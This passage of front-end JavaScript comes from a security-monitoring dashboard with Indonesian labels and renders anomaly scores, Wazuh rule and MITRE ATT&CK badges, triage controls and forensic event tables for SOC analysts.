      checklistItems.push(numMatch[1]);
      continue;
    }
    const secMatch = line.match(/^(?:[-*•]\s*)?\*\*([^*]+?):?\*\*\s*:?\s*(.*)$/);
    if (secMatch) {
      flushChecklist();
      const heading = secMatch[1].replace(/:$/, "").trim();
      const body = secMatch[2].trim();
      blocks.push(
        `<div class="space-y-0.5">` +
          `<div class="text-[10.5px] font-semibold uppercase tracking-wider text-slate-500">${escapeHtml(heading)}</div>` +
          (body ? `<div class="text-slate-700 leading-relaxed">${formatInlineAiMarkdown(body)}</div>` : "") +
        `</div>`
      );
      continue;
    }
    flushChecklist();
    const bulletClean = line.replace(/^[-*•]\s+/, "");
    blocks.push(`<p class="text-slate-700 leading-relaxed">${formatInlineAiMarkdown(bulletClean)}</p>`);
  }
  flushChecklist();
  return blocks.join("");
}

function populateFlyout(item) {
  if (!item) return;

  const itemAgent = item.agent_id || item.host_assigned || "WIN-SIM-VM01";
  const itemOs = String(item.os_type || "windows").toUpperCase();
  const itemBState = item.baseline_state_at_eval || "-";
  const metaEl = document.getElementById("insp-meta");
  if (metaEl) {
    metaEl.innerHTML = [
      `<span class="text-slate-700 font-semibold">${escapeHtml(item.user_id)}</span>`,
      `<span class="px-1.5 py-0.5 rounded bg-slate-100 border border-slate-200 text-slate-600">${escapeHtml(itemAgent)} · ${escapeHtml(itemOs)}</span>`,
      `<span>Peran: <strong class="text-slate-700 font-medium">${escapeHtml(item.profile_baseline || "-")}</strong></span>`,
      `<span>Baseline: <strong class="text-slate-700 font-medium">${escapeHtml(itemBState)}</strong></span>`,
      `<span>${escapeHtml(formatFullTime(item.window_start) || item.window_start)}</span>`,
      `<span class="text-slate-400 text-[10.5px] break-all">${escapeHtml(item.evaluation_id)}</span>`,
    ].join("");
  }

  const badge = document.getElementById("insp-badge");
  badge.className = sevBadgeClass(item.severity_level);
  badge.textContent = item.severity_level;

  const ensScore = Number(item.ensemble_risk_score || 0);
  const ensEl = document.getElementById("insp-ens");
  if (ensEl) {
    ensEl.textContent = ensScore.toFixed(2);
    const sevUp = String(item.severity_level || "NORMAL").toUpperCase();
    ensEl.className = "text-xl sm:text-2xl font-bold tnum leading-tight mt-0.5 " + (
      sevUp === "CRITICAL" ? "text-red-600" :
      sevUp === "WARNING" ? "text-orange-600" :
      sevUp === "NOTICE" ? "text-amber-600" : "text-emerald-600"
    );
  }
  const scoreModeEl = document.getElementById("insp-score-mode");
  if (scoreModeEl) {
    const srcRaw = String(item.detection_source || "");
    scoreModeEl.textContent = srcRaw.includes("COLD_START") ? "Proxy Heuristik" : "Hybrid Ensemble";
  }
  document.getElementById("insp-if").textContent = Number(item.if_risk_score).toFixed(2);
  document.getElementById("insp-xgb").textContent = Number(item.xgb_risk_score).toFixed(2);
  const srcEl = document.getElementById("insp-source");
  if (srcEl) {
    srcEl.innerHTML = "";
    const srcText = item.detection_source || "--";
    const srcSpan = document.createElement("span");
    srcSpan.className = "ueba-tip-trigger mono text-xs font-semibold text-slate-800 border-b border-dotted border-slate-400 cursor-help";
    srcSpan.textContent = srcText;
    setTipAttributes(srcSpan, describeDetectionSource(srcText));
    srcEl.appendChild(srcSpan);
  }

  const fe = item.forensic_evidence || {};
  const rulesWrap = document.getElementById("insp-rules");
  if (rulesWrap) {
    rulesWrap.innerHTML = "";
    const ruleList = fe.triggered_wazuh_rules || [];
    if (ruleList.length === 0) {
      const spEmpty = document.createElement("span");
      spEmpty.className = "text-xs text-slate-400";
      spEmpty.textContent = "Tidak ada rule spesifik";
      setTipAttributes(spEmpty, describeWazuhRule(""));
      rulesWrap.appendChild(spEmpty);
    } else {
      ruleList.forEach(r => {
        const sp = document.createElement("span");
        sp.className = "ueba-tip-trigger mono text-[11px] px-2 py-0.5 rounded bg-slate-100 border border-slate-200 text-slate-700 hover:border-blue-400 cursor-help";
        sp.textContent = String(r);
        setTipAttributes(sp, describeWazuhRule(r));
        rulesWrap.appendChild(sp);
      });
    }
  }

  const mitreWrap = document.getElementById("insp-mitre");
  const isElevatedEvent =
    String(item.severity_level || "NORMAL").toUpperCase() !== "NORMAL" ||
    Number(item.ensemble_risk_score || 0) >= 65.0;

  if (mitreWrap) {
    mitreWrap.innerHTML = "";
    const mitreList = item.mitre_techniques || [];
    if (mitreList.length === 0) {
      if (isElevatedEvent) {
        const devTag = document.createElement("span");
        devTag.className = "ueba-tip-trigger mono text-[11px] px-2 py-0.5 rounded bg-amber-50 border border-amber-200 text-amber-800 cursor-help";
        devTag.textContent = "Deviasi Statistik (tanpa signature)";
        setTipAttributes(devTag, {
          cat: "MITRE ATT&CK",
          title: "Penyimpangan Statistik Murni (Tanpa Signature)",
          body: "Skor risiko meningkat karena pola perilaku menyimpang dari baseline akun meskipun tidak cocok dengan aturan serangan MITRE ATT&CK.",
        });
        mitreWrap.appendChild(devTag);
      } else {
        const normTag = document.createElement("span");
        normTag.className = "ueba-tip-trigger text-xs text-slate-500 cursor-help";
        normTag.textContent = "Tidak ada teknik serangan terdeteksi";
        setTipAttributes(normTag, {
          cat: "MITRE ATT&CK",
          title: "Bersih — Tanpa Indikator Teknik Serangan",
          body: "Tidak ditemukan indikator serangan MITRE ATT&CK di dalam jendela aktivitas ini.",
        });
        mitreWrap.appendChild(normTag);
      }
    } else {
      mitreList.forEach(m => {
        const tag = document.createElement("span");
        tag.className = "ueba-tip-trigger inline-flex flex-wrap items-center gap-1.5 text-[11.5px] px-2 py-0.5 rounded bg-blue-50 border border-blue-200 text-blue-800 cursor-help";
        tag.innerHTML = `<strong class="mono font-semibold">${escapeHtml(m.technique_id)}</strong><span>${escapeHtml(m.name)}</span><span class="text-[10.5px] text-blue-600/80">(${escapeHtml(m.tactic)})</span>`;
        setTipAttributes(tag, describeMitreBadge(m));
        mitreWrap.appendChild(tag);
      });
    }
  }

  const ctxWrap = document.getElementById("insp-context-flags");
  if (ctxWrap) {
    ctxWrap.innerHTML = "";
    const cf = item.context_flags || {};
    const featsObj = item.features || {};
    const totalEv = Number(cf.total_events ?? featsObj.total_events ?? 0);
    const lowVolTh = Number(cf.low_volume_threshold ?? 10);
    const isLowVol = cf.low_volume_ratio_context !== undefined ? Boolean(cf.low_volume_ratio_context) : (totalEv > 0 && totalEv <= lowVolTh);

    let addedCtx = 0;
    if (isLowVol) {
      const lvBadge = document.createElement("span");
      lvBadge.className = "ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded bg-blue-50 border border-blue-200 text-blue-700 cursor-help";
      lvBadge.textContent = `Volume rendah (${totalEv} ≤ ${lowVolTh})`;
      setTipAttributes(lvBadge, {
        cat: "Konteks Analitik",
        title: "Penyesuaian Konteks Volume Kejadian Rendah",
        body: `Volume total hanya ${totalEv} event (≤ ${lowVolTh}), sehingga fitur rasio terlihat tinggi walaupun aksi absolutnya sedikit.`,
      });
      ctxWrap.appendChild(lvBadge);
      addedCtx += 1;
    }
    if (fe.credentials_redacted) {
      const credBadge = document.createElement("span");
      credBadge.className = "ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded bg-emerald-50 border border-emerald-200 text-emerald-700 cursor-help";
      credBadge.textContent = "Kredensial disensor";
      setTipAttributes(credBadge, {
        cat: "Keamanan Data (Privacy)",
        title: "Credential Scrubber Aktif",
        body: "Parameter sensitif (token, API key, atau password) otomatis disensor menjadi [REDACTED].",
      });
      ctxWrap.appendChild(credBadge);
      addedCtx += 1;
    }
    if (item.is_quarantined) {
      const qBadge = document.createElement("span");
      qBadge.className = "ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded bg-red-50 border border-red-200 text-red-700 font-semibold cursor-help";
      qBadge.textContent = "Dikarantina dari baseline";
      setTipAttributes(qBadge, {
        cat: "Anti-Poisoning Baseline",
        title: "Jendela Dikarantina dari Baseline",
        body: "Sanitization Gate memblokir jendela ini agar tidak meracuni profil perilaku normal pengguna.",
      });
      ctxWrap.appendChild(qBadge);
      addedCtx += 1;
    }
    if (cf.allowlist_learned || item.matched_allowlist_rule_id) {
      const ruleId = String(cf.matched_allowlist_rule_id || item.matched_allowlist_rule_id || "-");
      const preScore = cf.pre_allowlist_score !== undefined && cf.pre_allowlist_score !== null
        ? Number(cf.pre_allowlist_score).toFixed(2)
        : (item.pre_allowlist_score !== undefined && item.pre_allowlist_score !== null ? Number(item.pre_allowlist_score).toFixed(2) : "--");
      const alBadge = document.createElement("span");
      alBadge.className = "ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded bg-sky-50 border border-sky-200 text-sky-700 font-semibold cursor-help";
      alBadge.textContent = `ALLOWLIST (${ruleId} · asli ${preScore})`;
      setTipAttributes(alBadge, {
        cat: "Scoped Allowlist",
        title: `Diredam oleh Aturan ${ruleId}`,
        body: `Evaluasi ini memenuhi aturan Scoped Allowlist '${ruleId}' dengan 0 indikator Hard MITRE, sehingga skor asli (${preScore}) diredam ke NORMAL.`,
      });
      ctxWrap.appendChild(alBadge);
      addedCtx += 1;
    }
    if (cf.quarantine_overridden || item.quarantine_overridden) {
      const ovBadge = document.createElement("span");
      ovBadge.className = "ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded bg-indigo-50 border border-indigo-200 text-indigo-700 cursor-help";
      ovBadge.textContent = "Karantina dilepas (HITL)";
      setTipAttributes(ovBadge, {
        cat: "HITL Baseline Release",
        title: "Karantina Dilepas Analis SOC",
        body: "Jendela ini diverifikasi aman dan dilepas ke perhitungan clean_window_count setelah jendela selesai.",
      });
      ctxWrap.appendChild(ovBadge);
      addedCtx += 1;
    }
    if (addedCtx === 0) {
      const cleanBadge = document.createElement("span");
      cleanBadge.className = "ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded bg-emerald-50 border border-emerald-200 text-emerald-700 cursor-help";
      cleanBadge.textContent = "Lolos Sanitization Gate";
      setTipAttributes(cleanBadge, {
        cat: "Konteks Analitik",
        title: "Lolos Sanitization Gate & Volume Normal",
        body: "Jendela ini bersih dan aman digunakan untuk pembaruan baseline.",
      });
      ctxWrap.appendChild(cleanBadge);
    }
  }

  const aiBox = document.getElementById("insp-ai-box");
  const aiText = document.getElementById("insp-ai-text");
  if (aiBox && aiText) {
    if (item.ai_explanation_text && String(item.ai_explanation_text).trim()) {
      aiText.innerHTML = renderAiInvestigationHtml(item.ai_explanation_text);
      aiBox.classList.remove("hidden");
    } else {
      aiText.innerHTML = "";
      aiBox.classList.add("hidden");
    }
  }

  renderFlyoutPlaybook(item.recommended_playbook);

  const triageCard = document.getElementById("flyout-triage-card");
  if (triageCard) {
    const tInfo = triageBadgeInfo(item);
    const badgeEl = document.getElementById("triage-alert-label");
    if (badgeEl) {
      badgeEl.className = tInfo.cls;
      badgeEl.textContent = tInfo.label;
    }
    const selEl = document.getElementById("triage-status");
    if (selEl) {
      const isNonNormal = String(item.severity_level || "NORMAL").toUpperCase() !== "NORMAL" || Number(item.ensemble_risk_score || 0) >= 65.0;
      const autoOpt = selEl.querySelector('option[value="AUTO_CLEARED"]');
      if (autoOpt) autoOpt.disabled = isNonNormal;
      selEl.value = tInfo.code;
    }
    const notesEl = document.getElementById("triage-notes");
    if (notesEl) notesEl.value = item.analyst_notes || item.alert_analyst_notes || "";

    const metaEl = document.getElementById("triage-reviewed-meta");
    if (metaEl) {
      if (item.reviewed_by || item.reviewed_at) {
        metaEl.textContent = `Diperiksa oleh ${item.reviewed_by || "SOC_Analyst"} · ${(item.reviewed_at || "").replace("T", " ").slice(0, 19)}`;
      } else {
        metaEl.textContent = `Status bawaan model (${item.severity_level}) — belum ada tinjauan manual`;
      }
    }
    syncApproveLearnFlyoutState(item);
  }

  const madWrap = document.getElementById("insp-mad");
  madWrap.innerHTML = "";
  const madList = item.explainability_mad || [];
  if (madList.length === 0) {
    madWrap.innerHTML = `<div class="panel-sub">Tidak ada deviasi signifikan terhadap median profil.</div>`;
  } else {
    const maxZ = Math.max(...madList.map(m => Math.abs(m.robust_z_score || 0)), 5);
    madList.forEach(m => {
      const z = Number(m.robust_z_score || 0);
      const pct = Math.min(100, Math.round((Math.abs(z) / maxZ) * 100));
      const row = document.createElement("div");
      row.className = "p-3.5 rounded-xl bg-slate-50 border border-slate-200";
      row.innerHTML = `
        <div class="flex justify-between text-xs mono mb-2">
          <span class="text-slate-900 font-semibold">${escapeHtml(m.feature)}</span>
          <span class="text-orange-700 font-medium">Z=${z.toFixed(2)} (val=${m.observed_value}, med=${m.profile_median})</span>
        </div>
        <div class="w-full bg-slate-200 h-1.5 rounded-full overflow-hidden">
          <div class="bg-blue-600 h-1.5 rounded-full" style="width:${pct}%"></div>
        </div>
        <div class="text-xs text-slate-600 mt-2">${escapeHtml(m.reason || "")}</div>
      `;
      madWrap.appendChild(row);
    });
  }

  renderFlyoutTwoHopAttribution(fe);
  renderFlyoutWebDomains(fe);

  const cmds = fe.sample_command_lines || [];
  activeFlyoutCommands = Array.isArray(cmds) ? cmds.map(c => String(c)) : [];
  renderFlyoutCommands();

  const featTbody = document.getElementById("insp-features");
  if (featTbody) {
    featTbody.innerHTML = "";
    const feats = item.features || {};
    const keys = Object.keys(feats).length > 0 ? Object.keys(feats) : FEATURE_META.map(f => f.key);
    keys.forEach(k => {
      const val = feats[k] !== undefined ? feats[k] : "--";
      const tr = document.createElement("tr");
      tr.className = "kv-row";
      tr.innerHTML = `
        <td class="mono">${escapeHtml(k)}</td>
        <td class="mono text-slate-900 font-medium">${escapeHtml(val)}</td>
      `;
      featTbody.appendChild(tr);
    });
  }

  const jsonPre = document.getElementById("flyout-json-pre");
  if (jsonPre) {
    jsonPre.textContent = JSON.stringify(item, null, 2);
  }
}

function highlightSearchMatchHtml(text, rawQuery) {
  const safeText = escapeHtml(String(text || ""));
  const q = String(rawQuery || "").trim();
  if (!q) return safeText;
  const escapedQ = q.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
  const re = new RegExp(`(${escapedQ})`, "ig");
  return safeText.replace(
    re,
    '<mark style="background:rgba(251,191,36,0.32);color:inherit;border-radius:3px;padding:0 2px;font-weight:600">$1</mark>'
  );
}

function extractSearchMatchSnippet(item, rawQuery) {
  const q = String(rawQuery || "").trim().toLowerCase();
  const fe = item.forensic_evidence || {};
  const cmds = Array.isArray(fe.sample_command_lines) ? fe.sample_command_lines : [];
  const mitre = Array.isArray(item.mitre_techniques) ? item.mitre_techniques : [];
  const rules = Array.isArray(fe.triggered_wazuh_rules) ? fe.triggered_wazuh_rules : [];
  if (q) {
    const matchedCmd = cmds.find(c => String(c || "").toLowerCase().includes(q));
    if (matchedCmd) {
      const s = String(matchedCmd).replace(/\s+/g, " ").trim();
      const idx = s.toLowerCase().indexOf(q);
      const start = idx > 45 ? idx - 35 : 0;
      const sliced = (start > 0 ? "…" : "") + s.slice(start, start + 130) + (start + 130 < s.length ? "…" : "");
      return { label: "Perintah", text: sliced };
    }
    const matchedMitre = mitre.find(m =>
      `${m.technique_id || ""} ${m.name || ""} ${m.tactic || ""}`.toLowerCase().includes(q)
    );
    if (matchedMitre) {
      return {
        label: "MITRE",
        text: `${matchedMitre.technique_id || "-"} · ${matchedMitre.name || matchedMitre.tactic || ""}`.trim(),
      };
    }
    const matchedRule = rules.find(r => String(r || "").toLowerCase().includes(q));
    if (matchedRule) {
      return { label: "Rule Wazuh", text: `Rule ${matchedRule}` };
    }
    for (const [label, val] of [
      ["Sumber", item.detection_source],
      ["Triage", item.alert_triage_status],
      ["Profil", item.profile_baseline],
      ["Status", item.severity_level],
      ["Eval ID", item.evaluation_id],
      ["Waktu", item.window_start],
    ]) {
      if (val && String(val).toLowerCase().includes(q)) {
        return { label, text: String(val) };
      }
    }
  }
  const fallbackCmd = cmds[0] ? formatCommandOneLinePreview(cmds[0], 110) : "";
  return {
    label: fallbackCmd ? "Perintah" : "Sumber",
    text: fallbackCmd || String(item.detection_source || "-"),
  };
}

function renderDashboardSearchResults(filteredItems) {
  const panel = document.getElementById("dash-search-results-panel");
  const tbody = document.getElementById("tbody-dash-search-results");
  const subEl = document.getElementById("dash-search-results-sub");
  const footEl = document.getElementById("dash-search-results-foot");
  if (!panel || !tbody) return;

  const rawQuery = (document.getElementById("event-search")?.value || "").trim();
  if (!rawQuery) {
    panel.classList.add("hidden");
    tbody.innerHTML = "";
    if (footEl) footEl.classList.add("hidden");
    return;
  }

  panel.classList.remove("hidden");
  const sorted = (filteredItems || []).slice().reverse();
  const maxRows = 15;
  const shown = sorted.slice(0, maxRows);

  if (subEl) {
    subEl.textContent = `${sorted.length} evaluasi cocok dengan "${rawQuery}" — klik baris untuk membuka detail forensik.`;
  }

  tbody.innerHTML = "";
  if (sorted.length === 0) {
    tbody.innerHTML = `<tr><td colspan="7" class="text-center text-slate-500 py-7">Tidak ada evaluasi yang cocok dengan kata kunci <span class="mono font-semibold">"${escapeHtml(rawQuery)}"</span>.</td></tr>`;
    if (footEl) footEl.classList.add("hidden");
    return;
  }

  shown.forEach(it => {
    const tr = document.createElement("tr");
    tr.className = "cursor-pointer";
    if (selectedEvalId && it.evaluation_id === selectedEvalId) {
      tr.classList.add("active-row");
    }
    const tInfo = triageBadgeInfo(it);
    const snippet = extractSearchMatchSnippet(it, rawQuery);
    const hostTxt = it.agent_id || it.host_assigned || "WIN-SIM-VM01";
    const cfRow = it.context_flags || {};
    const allowLearnBadge = (cfRow.allowlist_learned || it.matched_allowlist_rule_id)
      ? ` <span class="mono text-[10px] px-1.5 py-0.5 rounded-full bg-sky-50 border border-sky-200 text-sky-700 font-semibold">ALLOWLIST</span>`
      : "";
    tr.innerHTML = `
      <td class="text-slate-400">▸</td>
      <td class="mono text-xs whitespace-nowrap text-slate-600">${escapeHtml(formatFullTime(it.window_start))}</td>
      <td class="whitespace-nowrap">
        <div class="mono font-semibold link text-xs">${escapeHtml(it.user_id)}</div>
        <div class="mono text-[10.5px] text-slate-500">${escapeHtml(hostTxt)}</div>
      </td>
      <td class="whitespace-nowrap"><span class="${sevBadgeClass(it.severity_level)}">${escapeHtml(it.severity_level)}</span>${allowLearnBadge}</td>
      <td class="whitespace-nowrap"><span class="${tInfo.cls}">${escapeHtml(tInfo.label)}</span></td>
      <td class="mono font-semibold text-slate-900 whitespace-nowrap">${Number(it.ensemble_risk_score || 0).toFixed(2)}</td>
      <td class="max-w-[380px] text-xs">
        <span class="mono text-[10px] px-1.5 py-0.5 rounded bg-slate-100 border border-slate-200 text-slate-600 mr-1.5">${escapeHtml(snippet.label)}</span>
        <span class="mono text-slate-700">${highlightSearchMatchHtml(snippet.text, rawQuery)}</span>
      </td>
    `;
    tr.addEventListener("click", () => openFlyout(it));
    tbody.appendChild(tr);
  });

  if (footEl) {
    if (sorted.length > maxRows) {
      footEl.textContent = `Menampilkan ${maxRows} evaluasi terbaru dari ${sorted.length} kecocokan. Klik "Buka semua di Riwayat Event →" untuk melihat seluruhnya.`;
      footEl.classList.remove("hidden");
    } else {
      footEl.classList.add("hidden");
    }
  }
}

function renderForensicsTable() {
  const tbody = document.getElementById("tbody-forensics");
  if (!tbody) return;

  const list = getFilteredItems().slice().reverse();

  const countEl = document.getElementById("events-count");
  if (countEl) countEl.textContent = String(list.length);

  tbody.innerHTML = "";
  if (list.length === 0) {
    tbody.innerHTML = `<tr><td colspan="10" class="text-center text-slate-500 py-8">Belum ada event evaluasi untuk filter saat ini.</td></tr>`;
    return;
  }
  list.forEach(it => {
    const tr = document.createElement("tr");
    if (selectedEvalId && it.evaluation_id === selectedEvalId) {
      tr.classList.add("active-row");
    }

    const fe = it.forensic_evidence || {};
    const rawFirstCmd = (fe.sample_command_lines || [])[0] || "";
    const firstCmd = formatCommandOneLinePreview(rawFirstCmd, 88);
    const desc = firstCmd ? `${it.detection_source} — ${firstCmd}` : `${it.detection_source}`;
    const rawRules = fe.triggered_wazuh_rules || [];
    const rulesHtml = rawRules.length > 0
      ? rawRules
          .map(r => {
            const rInfo = describeWazuhRule(r);
            return `<span class="ueba-tip-trigger inline-block mono text-[10.5px] px-1.5 py-0.5 rounded bg-slate-100 border border-slate-200 text-slate-600 hover:border-blue-300" ${tipAttrsHtml(rInfo)}>${escapeHtml(r)}</span>`;
          })
          .join(" ")
      : `<span class="text-slate-400">-</span>`;
    const isElevRow =
      String(it.severity_level || "NORMAL").toUpperCase() !== "NORMAL" ||
      Number(it.ensemble_risk_score || 0) >= 65.0;
    const cfRow = it.context_flags || {};
    const totalEvRow = Number(cfRow.total_events ?? (it.features || {}).total_events ?? 0);
    const lowVolThRow = Number(cfRow.low_volume_threshold ?? 10);
    const isLowVolRow = cfRow.low_volume_ratio_context !== undefined ? Boolean(cfRow.low_volume_ratio_context) : (totalEvRow > 0 && totalEvRow <= lowVolThRow);

    let mitreBadges = (it.mitre_techniques || [])
      .map(m => {
        const mInfo = describeMitreBadge(m);
        return `<span class="ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded-full bg-blue-50 border border-blue-200 text-blue-700" ${tipAttrsHtml(mInfo)}>${escapeHtml(m.technique_id)}</span>`;
      })
      .join(" ");
    if (!mitreBadges) {
      mitreBadges = isElevRow
        ? `<span class="ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded-full bg-amber-50 border border-amber-200 text-amber-800" ${tipAttrsHtml({ cat: "MITRE ATT&CK", title: "Deviasi Statistik Murni", body: "Skor risiko naik akibat deviasi perilaku terhadap baseline profil tanpa kecocokan signature MITRE ATT&CK." })}>STAT-DEVIATION</span>`
        : `<span class="ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-500" ${tipAttrsHtml({ cat: "MITRE ATT&CK", title: "Normal — Tanpa Teknik Serangan", body: "Tidak ada signature MITRE ATT&CK atau indikator serangan pada jendela bersih ini." })}>-</span>`;
    }
    if (isLowVolRow && isElevRow) {
      mitreBadges += ` <span class="ueba-tip-trigger mono text-[10.5px] px-2 py-0.5 rounded-full bg-blue-50 border border-blue-200 text-blue-700" ${tipAttrsHtml({ cat: "Konteks Analitik", title: "Konteks Volume Rendah", body: `total_events=${totalEvRow} (<= ${lowVolThRow}): rasio tampak besar karena jumlah aksi absolut kecil.` })}>LOW-VOL</span>`;
    }
    const tInfo = triageBadgeInfo(it);
    const srcTip = describeDetectionSource(it.detection_source);
    const allowLearnBadge = (cfRow.allowlist_learned || it.matched_allowlist_rule_id)
      ? ` <span class="ueba-tip-trigger mono text-[10px] px-2 py-0.5 rounded-full bg-sky-50 border border-sky-200 text-sky-700 font-semibold" ${tipAttrsHtml({ cat: "Scoped Allowlist", title: `ALLOWLIST_LEARNED · ${String(cfRow.matched_allowlist_rule_id || it.matched_allowlist_rule_id || "-")}`, body: `Rule ID: ${String(cfRow.matched_allowlist_rule_id || it.matched_allowlist_rule_id || "-")} · Skor asli sebelum peredaman: ${cfRow.pre_allowlist_score ?? it.pre_allowlist_score ?? "--"}.` })}>ALLOWLIST_LEARNED</span>`
      : "";

    tr.innerHTML = `
      <td class="text-slate-400">▸</td>
      <td class="mono text-xs whitespace-nowrap text-slate-600">${escapeHtml(formatFullTime(it.window_start))}</td>
      <td class="mono text-xs text-slate-700">${escapeHtml(it.host_assigned || "WIN-SIM-VM01")}</td>
      <td class="mono font-semibold link">${escapeHtml(it.user_id)}</td>
      <td class="max-w-[300px] truncate mono text-xs text-slate-700"><span class="ueba-tip-trigger border-b border-dotted border-slate-300" ${tipAttrsHtml({ cat: srcTip.cat, title: srcTip.title, body: `${srcTip.body}${firstCmd ? ` | Sampel: ${firstCmd}` : ""}` })}>${escapeHtml(desc)}</span></td>
      <td class="whitespace-nowrap"><span class="${sevBadgeClass(it.severity_level)}">${escapeHtml(it.severity_level)}</span>${allowLearnBadge}</td>
      <td><span class="${tInfo.cls}">${escapeHtml(tInfo.label)}</span></td>
      <td class="mono font-semibold text-slate-900">${Number(it.ensemble_risk_score).toFixed(2)}</td>
      <td class="whitespace-nowrap">${mitreBadges}</td>
      <td class="mono text-xs text-slate-500"><div class="flex flex-wrap gap-1">${rulesHtml}</div></td>
    `;
    tr.addEventListener("click", () => openFlyout(it));
    tbody.appendChild(tr);
  });
}

// ============================================================================
// 6. FETCH TIMELINE, USERS & ALERTS
// ============================================================================
async function openLatestForUser(userObj) {
  const localMatch = [...currentTimelineItems].reverse().find(it =>
    it.user_id === userObj.user_id &&
    (!userObj.agent_id || (it.agent_id || it.host_assigned) === userObj.agent_id)
  );
  if (localMatch) {
    openFlyout(localMatch);
    return;
  }
  try {
    const agQuery = userObj.agent_id ? `&agent_id=${encodeURIComponent(userObj.agent_id)}` : "";
    const res = await apiFetch(`${API_BASE}/users/${encodeURIComponent(userObj.user_id)}/history?limit=1${agQuery}`);
    const data = await res.json();
    const rec = (data.history || [])[0];
    if (rec) {
      openFlyout({
        ...rec,
        user_id: userObj.user_id,
        profile_baseline: data.profile?.profile_baseline || userObj.profile_baseline,
        host_assigned: data.profile?.host_assigned || userObj.host_assigned
      });
    } else {
      showToast(`Belum ada riwayat evaluasi untuk ${userObj.user_id}.`, "warn");
    }
  } catch (e) {
    showToast(`Gagal memuat riwayat ${userObj.user_id}: ${e.message}`, "error");
  }
}

function updateTriageSummaryBar(summary) {
  if (!summary || !summary.counts) return;
  const c = summary.counts;
  const setTxt = (id, v) => {
    const el = document.getElementById(id);
    if (el) el.textContent = String(v ?? 0);
  };
  setTxt("tsum-total", summary.total_events);
  setTxt("tsum-unreviewed", c.UNREVIEWED);
  setTxt("tsum-investigating", c.INVESTIGATING);
  setTxt("tsum-confirmed", c.CONFIRMED_TRUE);
  setTxt("tsum-fp", c.FALSE_POSITIVE);
  setTxt("tsum-benign", c.BENIGN_ANOMALY);
  setTxt("tsum-autocleared", c.AUTO_CLEARED);
  setTxt("tsum-grey", summary.grey_zone_45_65 ?? 0);
}

function computeClientTriageSummary(items) {
  const counts = {
    AUTO_CLEARED: 0,
    UNREVIEWED: 0,
    INVESTIGATING: 0,
    CONFIRMED_TRUE: 0,
    FALSE_POSITIVE: 0,
    BENIGN_ANOMALY: 0,
  };
  let grey = 0;
  (items || []).forEach(it => {
    const code = resolveTriageStatus(it);
    if (counts[code] !== undefined) counts[code] += 1;
    const sc = Number(it.ensemble_risk_score || 0);
    if (code === "AUTO_CLEARED" && sc >= 45.0 && sc < 65.0) grey += 1;
  });
  return {
    total_events: (items || []).length,
    counts,
    grey_zone_45_65: grey,
  };
}

let timelineInFlight = false;

async function fetchTimeline() {
  if (timelineInFlight) return;
  timelineInFlight = true;
  try {
    const res = await apiFetch(`${API_BASE}/telemetry/timeline?model=all&limit=300`);
    if (!res.ok) return;
    const data = await res.json();
    currentTimelineItems = (data.timeline || []).map(it => ({
      ...it,
      triage_status: resolveTriageStatus(it),
    }));
    currentDbCountsSummary = Array.isArray(data.db_counts_summary) ? data.db_counts_summary : [];
    currentTotalDbRecords = Number(data.total_db_records || currentTimelineItems.length || 0);
    applyAllFiltersAndRedraw(false);
  } catch (e) {
    console.error("Failed fetching timeline:", e);
  } finally {
    timelineInFlight = false;
  }
}

function syncUserFilterOptions() {
  const sel = document.getElementById("filter-user");
  if (!sel) return;
  const agentFilter = document.getElementById("filter-agent")?.value || "ALL";
  const hideSeed = !runtimeUiPrefs.show_seed_events && agentFilter === "ALL";
  const prev = sel.value || "ALL";

  const userProfilesMap = new Map();
  (currentUsersProfiles || []).forEach(u => {
    const aid = u.agent_id || u.host_assigned || "";
    if (hideSeed && aid === "WIN-SIM-VM01") return;
    if (agentFilter !== "ALL" && aid && aid !== agentFilter) return;
    const uid = String(u.user_id || "").trim();
    if (!uid) return;
    if (!userProfilesMap.has(uid)) userProfilesMap.set(uid, new Set());
    if (u.profile_baseline) userProfilesMap.get(uid).add(String(u.profile_baseline));
  });
  (currentTimelineItems || []).forEach(it => {
    const aid = it.agent_id || it.host_assigned || "";
    const isSeed = Number(it.is_baseline_seed || 0) === 1 || aid === "WIN-SIM-VM01" || String(it.evaluation_id || "").startsWith("SEED-");
    if (hideSeed && isSeed) return;
    if (agentFilter !== "ALL" && aid && aid !== agentFilter) return;
    const uid = String(it.user_id || "").trim();
    if (!uid) return;
    if (!userProfilesMap.has(uid)) userProfilesMap.set(uid, new Set());
    if (it.profile_baseline) userProfilesMap.get(uid).add(String(it.profile_baseline));
  });

  const sortedUsers = [...userProfilesMap.keys()].sort((a, b) => {
    const aBucket = a.startsWith("__") ? 1 : 0;
    const bBucket = b.startsWith("__") ? 1 : 0;
    if (aBucket !== bBucket) return aBucket - bBucket;
    return a.localeCompare(b);
  });

  sel.innerHTML = `<option value="ALL">Semua Pengguna (${sortedUsers.length})</option>`;
  sortedUsers.forEach(uid => {
    const opt = document.createElement("option");
    opt.value = uid;
    const profs = [...(userProfilesMap.get(uid) || [])].filter(Boolean);
    opt.textContent = profs.length ? `${uid} · ${profs.join("/")}` : uid;
    sel.appendChild(opt);
  });
  if ([...sel.options].some(o => o.value === prev)) sel.value = prev;
  else sel.value = "ALL";
}

function renderUsersAndAlerts() {
  syncUserFilterOptions();
  const agentFilter = document.getElementById("filter-agent")?.value || "ALL";
  const userFilter = document.getElementById("filter-user")?.value || "ALL";
  const hideSeed = !runtimeUiPrefs.show_seed_events && agentFilter === "ALL";

  const users = (currentUsersProfiles || []).filter(u => {
    const aid = u.agent_id || u.host_assigned || "WIN-SIM-VM01";
    if (hideSeed && aid === "WIN-SIM-VM01") return false;
    if (agentFilter !== "ALL" && aid !== agentFilter) return false;
    if (userFilter !== "ALL" && u.user_id !== userFilter) return false;
    return true;
  });

  const escUsers = users.filter(u => {
    const s = String(u.account_status || "").toUpperCase();
    return s === "WARNING" || s === "INVESTIGATING" || s.includes("COMPROMISED");
  }).length;
  const kpiEscEl = document.getElementById("kpi-escalated");
  if (kpiEscEl) kpiEscEl.textContent = `${escUsers} / ${users.length}`;

  const uTbody = document.getElementById("tbody-users");
